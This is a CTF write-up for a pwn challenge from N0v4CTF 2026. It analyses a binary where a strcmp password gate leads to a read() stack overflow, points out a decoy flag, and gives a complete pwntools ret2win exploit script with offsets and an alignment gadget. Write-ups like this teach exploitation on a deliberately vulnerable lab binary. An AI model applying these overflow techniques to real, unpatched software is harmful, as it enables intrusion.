---
title: eazy eazy eazy men
date: 2026-11-30
category: pwn
event: N0v4CTF 2026
standfirst: >-
  Non-PIE ELF with a strcmp gate guarding an read() stack overflow. The flag-looking string in .rodata is a decoy printed on the failure path; the intended route is to pass the gate and ret2win.
summary: N0v4CTF 2026 · strcmp gate, a decoy flag in .rodata, ret2win
solver: w6rst
points: 500
files:
  - chall
checksec:
  relro: Partial
  canary: false
  nx: false
  pie: false
  rpath: none
  runpath: none
  fortify: false
---

## Challenge Analysis

The binary is a 64-bit ET_EXEC (no PIE), dynamically linked, with an executable stack (`GNU_STACK RWE`) and partial RELRO.

`vuln()` is easy to read from the disassembly:

<div class="code">
<pre><code>40126b  lea rax, "Name Name..." ; puts
401289  call printf("&gt; ")
4012a1  call fgets(buf, 0x20, stdin)       ; buf at rbp-0x60
4012b7  call strcspn(buf, "\n")            ; strip newline
4012d2  call strcmp(buf, "r3tn3c")
4012d9  je   4012f4                        ; equal -&gt; overflow path
4012db  lea rax, "Flag is: NVR{0hhh_b4by_v3ry_g00d}"
4012e5  call puts
4012ef  call exit(1)
4012f4  ... puts("Talk Talk ...???")
40132c  call read(0, buf+0x20, 0xc8)        ; buf-0x40, 0xc8 bytes
401332  leave
401333  ret</code></pre>
</div>

The challenge text hints at both traps: "don't let sweet lies blind you" refers to the fake flag, and "a door locked with carelessness" is the `strcmp` gate that is trivially bypassed once you know the literal.

`win()` prints a banner and calls `system("cat flag.txt")`, so it is a classic ret2win.

## Vulnerability

The input gate is not a security boundary: `"r3tn3c"` is a constant in `.rodata`, and sending it takes the branch to the second `read()`.

That second `read` is the bug: it writes `0xc8` (200) bytes into a buffer starting at `rbp-0x40`, while the stack frame only reserves space up to `rbp`. That overwrites the saved `rbp` and the return address.

Offsets:

<div class="code">
<pre><code>buffer start         rbp-0x40
saved rbp            rbp+0x00   -&gt; 0x40 bytes into the write
return address       rbp+0x08   -&gt; 0x48 bytes into the write</code></pre>
</div>

There is no stack canary, so the return address can be replaced directly.

## Exploitation

1. Read the first `> ` prompt, send `r3tn3c` (line-oriented, so `sendlineafter`).
2. Read the second `> ` prompt and send `0x48` bytes of padding followed by `win()`.
3. An extra `ret` gadget goes before `win()`.

The extra `ret` is not cosmetic. `win()` calls `system`, which reaches `movaps` instructions that require 16-byte alignment. Returning straight into `win` leaves `rsp` misaligned and the process dies inside libc **after** the first `puts`, which looks like "the exploit half-worked". Inserting a plain `ret` shifts `rsp` by 8 and fixed it; verified locally by comparing the output with and without the gadget.

Run `python3 exploit.py <host> <port> REMOTE` (add `GDB` for a debugger session):

<div class="code">
  <div class="code-cap">exploit.py</div>
<pre><code><span class="k">from</span> pwn <span class="k">import</span> *
<!-- -->
<span class="k">def</span> start(argv=[], *a, **kw):
    <span class="k">if</span> args.GDB:
        <span class="k">return</span> gdb.debug([exe] + argv, gdbscript=gdbscript, *a, **kw)
    <span class="k">elif</span> args.REMOTE:
        <span class="k">return</span> remote(sys.argv[<span class="n">1</span>], int(sys.argv[<span class="n">2</span>]), *a, **kw)
    <span class="k">else</span>:
        <span class="k">return</span> process([exe] + argv, *a, **kw)
<!-- -->
gdbscript = <span class="s">'''
init-pwndbg
set follow-fork-mode parent
set follow-exec-mode same
continue
'''</span>.format(**locals())
<!-- -->
exe = <span class="s">'./chall'</span>
elf = context.binary = ELF(exe, checksec=<span class="k">False</span>)
context.terminal = [<span class="s">'tmux'</span>, <span class="s">'splitw'</span>, <span class="s">'-h'</span>]
context.log_level = <span class="s">'debug'</span>
<!-- -->
<span class="k">def</span> logleak(name, val):  log.success(name+<span class="s">' = %#x'</span> % val)
<span class="k">def</span> loglibc(): log.success(<span class="s">'libc addr = %#x'</span> % libc.address)
<span class="k">def</span> logpie(): log.success(<span class="s">'pie addr = %#x'</span> % elf.address)
<span class="k">def</span> sa(delim,data): <span class="k">return</span> io.sendafter(delim,data)
<span class="k">def</span> sla(delim,line): <span class="k">return</span> io.sendlineafter(delim,line)
<span class="k">def</span> sl(line): <span class="k">return</span> io.sendline(line)
<!-- -->
<!-- -->
<span class="c"># ===========================================================</span>
<span class="c">#                    EXPLOIT GOES HERE</span>
<span class="c"># ===========================================================</span>
<!-- -->
offset = <span class="n">0x48</span>
ret = <span class="n">0x40101a</span>          
<!-- -->
io = start()
<!-- -->
payload = flat(
    b<span class="s">'A'</span> * offset,
    p64(ret),
    p64(elf.sym[<span class="s">'win'</span>]),
)
<!-- -->
sla(b<span class="s">'&gt; '</span>, b<span class="s">'r3tn3c'</span>)
sa(b<span class="s">'&gt; '</span>, payload)
<!-- -->
io.interactive()</code></pre>
</div>
